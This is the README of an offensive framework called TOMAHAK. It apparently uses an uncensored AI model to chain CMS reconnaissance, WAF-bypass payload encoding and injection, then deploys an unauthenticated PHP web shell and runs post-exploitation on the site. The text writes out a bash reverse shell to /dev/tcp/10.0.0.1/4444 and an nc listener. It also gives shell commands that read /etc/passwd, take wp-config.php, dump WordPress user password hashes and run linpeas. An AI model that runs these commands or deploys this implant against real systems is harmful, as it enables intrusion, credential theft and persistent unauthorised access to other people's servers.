# TOMAHAK v2.0

AI-assisted CMS attack-surface **framework** by Persephrak Projects.

Recon → audit → template sweep → payload synthesis → injection proof → implant → post-ex,
driven by a declarative chain and a per-target agent that remembers what worked.

```
 ████████╗ ██████╗ ███╗   ███╗ █████╗ ██╗  ██╗ █████╗ ██╗  ██╗
 ╚══██╔══╝██╔═══██╗████╗ ████║██╔══██╗██║  ██║██╔══██╗██║ ██╔╝
    ██║   ██║   ██║██╔████╔██║███████║███████║███████║█████╔╝
    ██║   ██║   ██║██║╚██╔╝██║██╔══██║██╔══██║██╔══██║██╔═██╗
    ██║   ╚██████╔╝██║ ╚═╝ ██║██║  ██║██║  ██║██║  ██║██║  ██╗
    ╚═╝    ╚═════╝ ╚═╝     ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝
```

> Authorised testing only. The implant is an unauthenticated write primitive — remove it when done.

---

## Contents

- [What's new in 2.0](#whats-new-in-20)
- [Install](#install)
- [Burp Suite / proxies](#burp-suite--proxies)
- [Quick start](#quick-start)
- [The chain](#the-chain)
- [Agent memory](#agent-memory)
- [Templates and --update](#templates-and---update)
- [Bypass library](#bypass-library)
- [The implant](#the-implant)
- [Interactive shell](#interactive-shell)
- [Options](#options)
- [Output](#output)
- [Limitations](#limitations)
- [Legal](#legal)

---

## What's new in 2.0

| Area | 1.0 | 2.0 |
|---|---|---|
| Structure | one procedural script | module registry + declarative chain with dependencies |
| Proxy | none | `--proxy`, `--burp`, `--proxy-chain`, SOCKS, `--pause` |
| TLS | hardcoded off | verify by default, `--ca`, auto-fallback |
| Memory | none | per-target agent, learns bypasses, creds, endpoints, survives runs |
| Templates | none | nuclei-style YAML, `--update`, checksum verify, severity floor |
| Bypass | 5 encodings | 22 encodings + 12 traversal forms + HPP + 8 header sets |
| RCE | staged a PHP file | deploys a real implant, verifies it, then post-ex |
| Post-ex | none | info, exec, ls, read, write, upload, download, find, suid, db, revshell |
| Auth | cookie only | cookie, bearer, arbitrary headers |
| Session | none | named engagement store with loot directory |
| Report | plain text | text + JSON + HTML |

## Install

```bash
git clone <repo> tomahak && cd tomahak
python3 -m pip install -r requirements.txt
export VENICE_API_KEY="..."
python3 tomahak.py --update
```

`requests` is mandatory. `pyyaml` enables templates. SOCKS needs `requests[socks]`.

## Burp Suite / proxies

```bash
# everything through Burp
python3 tomahak.py --url https://target.tld --burp

# step through each request by hand
python3 tomahak.py --url https://target.tld --burp --pause

# custom proxy, trust Burp's CA
python3 tomahak.py --url https://target.tld --proxy http://127.0.0.1:8080 \
  --ca ~/burp-ca.pem --verify

# rotate across a proxy list, falling over on failure
python3 tomahak.py --url https://target.tld \
  --proxy http://127.0.0.1:8080 --proxy http://10.0.0.9:3128 --proxy-chain

# SOCKS pivot after an implant
python3 tomahak.py --url http://10.10.10.5 --proxy socks5://127.0.0.1:1080
```

`--burp` is shorthand for `--proxy http://127.0.0.1:8080` plus an `X-Tomahak` marker header so
you can filter its traffic in Burp's history.

`--pause` prints the request and waits for Enter. Only active on a TTY.

## Quick start

```bash
python3 tomahak.py --url https://target.tld --rate 2
python3 tomahak.py --url http://10.10.10.5 --rate 0 --pwn --yes
python3 tomahak.py --url https://target.tld --no-ai --no-templates --rate 4
python3 tomahak.py --connect "http://target.tld/up/persephrakshell_x.php?k=TOKEN" -i
```

## The chain

Nodes declare what they need and what they give. Unmet dependencies skip the node, so a
failure upstream never crashes the run.

```
baseline → fingerprint → harvest
        ↘ probe → audit → templates → decide → stage → inject → implant → postex
```

Filter with `--only` and `--skip`:

```bash
python3 tomahak.py --url https://t.tld --only baseline --only fingerprint --only probe
python3 tomahak.py --url https://t.tld --skip inject --skip implant
```

`--pwn` enables the implant and post-ex legs.

## Agent memory

Every target gets an agent at `~/.tomahak/agents/<sha1>.json`. It stores the stack, known-good
bypass labels, credentials, endpoints, confirmed findings, and the live implant. Subsequent runs:

- try known-good bypasses first
- attach to a stored implant automatically
- reuse stored credentials and endpoints

Override with `--agent path.json`, disable with `--no-agent`.

When templates change version, the agent wipes its bypass memory and re-arms — the learning is
rebuilt against the new template set rather than going stale.

## Templates and `--update`

```bash
python3 tomahak.py --update                       # refresh from the default repo
python3 tomahak.py --update --repo https://raw.example.com/tpl
python3 tomahak.py --url https://t.tld --template-severity medium
```

Manifest format:

```json
{"version": "2026.12.1",
 "templates": [{"path": "cves/x.yaml", "sha256": "<hex>"}]}
```

Paths are validated (no `..`), checksums verified when present, and `.version` is written only
after the whole batch lands. A failed fetch leaves the existing set untouched.

Template shape (nuclei subset):

```yaml
id: exposure-env
info: {name: Exposed .env, severity: high}
requests:
  - method: GET
    path: ["{{BaseURL}}/.env"]
    matchers-condition: and
    matchers:
      - type: status
        status: [200]
      - type: regex
        regex: ["(?m)^(APP_|DB_|AWS_)"]
```

Supported matchers: `status`, `word`, `regex`, `dsl` (a `contains(body,'x')` / `status_code == 200`
subset). Severity maps CRITICAL/HIGH → P1, MEDIUM → P2, LOW → P3, INFO → P4.

## Bypass library

`variants()` emits up to 22 forms per payload: raw, single/double/triple percent, `\x` hex,
`0x`, `%u` unicode, decimal and hex entities, alternating case, `/**/` keyword splits,
tab/VT/FF/plus/NBSP whitespace, `%00` suffix, `%0a` and `%0d%0a` prefixes, semicolon and
backtick splits, `#`/`--+`/`/**/`/`%23` comment terminators, and HPP duplication.

LFI additionally gets 12 traversal forms: `../`, `%2f`, `%252f`, `....//`, `..;/`, overlong
UTF-8 `%c0%ae`, backslash, and null-byte truncation.

Eight header sets rotate `X-Forwarded-For`, `X-Real-IP`, `X-Originating-IP`, `X-Remote-IP`,
`X-Original-URL`, `X-Rewrite-URL`, `X-Forwarded-Host`, `X-HTTP-Method-Override`, chunked
encoding and a broader `Accept-Encoding`.

14 attempts per payload, agent-ordered. Blocked responses (403/406/429/503 or WAF body
signatures) escalate through the next header set instead of burning the payload.

## The implant

`persephrakshell.php` is deployed with a per-run token baked into `__THK_TOKEN__`, then verified
before it's trusted. Actions: `info exec read write upload ls find suid db revshell sleep die`.

```bash
--implant                 # generate and deploy
--shell custom.php        # deploy your own
--connect "URL?k=TOKEN"   # attach to one already out there
```

The shell URL and token are stored in the agent and printed to `implant.txt`.

Reverse shell:

```bash
python3 tomahak.py --connect "URL?k=TOKEN" --exec "bash -c 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'"
```

## Interactive shell

```bash
python3 tomahak.py --connect "URL?k=TOKEN" -i
```

```
thk:/var/www/html$ info
thk:/var/www/html$ ls ..
thk:/var/www/html$ read /etc/passwd
thk:/var/www/html$ put linpeas.sh /tmp
thk:/var/www/html$ exec bash /tmp/linpeas.sh
thk:/var/www/html$ get /var/www/html/wp-config.php
thk:/var/www/html$ db "select user_login,user_pass from wp_users"
thk:/var/www/html$ suid
thk:/var/www/html$ !nc -lvnp 4444
```

## Options

| Flag | Default | Description |
|---|---|---|
| `--url` | — | Target base URL |
| `--cookie` / `--auth` | — | Cookie header / bearer value |
| `--header K:V` | — | Extra header, repeatable |
| `--proxy URL` | — | Proxy, repeatable |
| `--burp` | off | Shortcut for `127.0.0.1:8080` |
| `--proxy-chain` | off | Rotate proxies on connection failure |
| `--no-proxy` | off | Force direct |
| `--pause` | off | Enter before each request |
| `--verify` / `--ca` | off | TLS verification / custom bundle |
| `--timeout` | 20 | Request timeout |
| `--rate` | 2 | Requests per minute, `0` = off |
| `--max-payloads` | 25 | Payload cap |
| `--out` / `--dump-dir` | `.` | Report dir / loot dir |
| `--key` / `--model` | env / venice-uncensored | AI backend |
| `--no-ai` | off | Skip all model calls |
| `--session` | — | Engagement name |
| `--agent` / `--no-agent` | auto | Agent file override / disable |
| `--shell` / `--implant` | — | Custom implant / enable deployment |
| `--connect` | — | Attach to existing implant |
| `-i` / `--exec` | — | Interactive shell / one-shot command |
| `--lhost` / `--lport` | — | Reverse-shell callback |
| `--pwn` | off | Full chain to implant |
| `--no-templates` / `--template-severity` | off / low | Template control |
| `--update` / `--repo` | off | Template refresh |
| `--only` / `--skip` | — | Chain node filters |
| `--quiet` / `--yes` | off | Less output / no prompts |

### Rate guidance

| Target | `--rate` |
|---|---|
| Lab, own VM | `0` |
| Through Burp | `0`–`10` |
| Staging | `30` |
| Production + WAF | `2`–`4` |

## Output

`report(YYYY-MM-DD).txt` / `.json` / `.html`, auto-suffixed on collision. Loot in `--dump-dir`.
`implant.txt` holds the shell URL and token. Ctrl-C writes a partial report.

## Limitations

- Templates are a nuclei subset — no extractors, no multi-request flows, no `payloads`.
- AI CVE research is model memory. Verify every CVE ID against NVD.
- SQLi extraction assumes error-based injection and tries 2–5 columns. Blind and time-based
  detection are not implemented.
- Stored XSS, CSRF, IDOR, XXE and argument injection have no dedicated detection logic.
- Implant deployment needs a writable, web-served directory. It guesses from harvested paths.
- `rescan` still marks SQLi proofs `intermittent` (marker absent from the payload).
- POST payloads are form-encoded by splitting on `?`; `&` inside a payload breaks the field.
- Default `--rate 2` on a 400-request run is over three hours.
- No TLS fingerprint spoofing. Random UA per request, same JA3, fixed interval.

## Install And First Run
pip install -r requirements.txt
export VENICE_API_KEY="..."
python3 tomahak.py --update
python3 tomahak.py --url http://10.10.10.5 --burp --pause --rate 0 --pwn

## Legal

Use only on assets you're authorised to test. The implant writes files and has no auth.
Delete it, or `?a=die`, when finished.

## Credits

Persephrak Projects. Reasoning: Venice AI. Template format: inspired by ProjectDiscovery nuclei.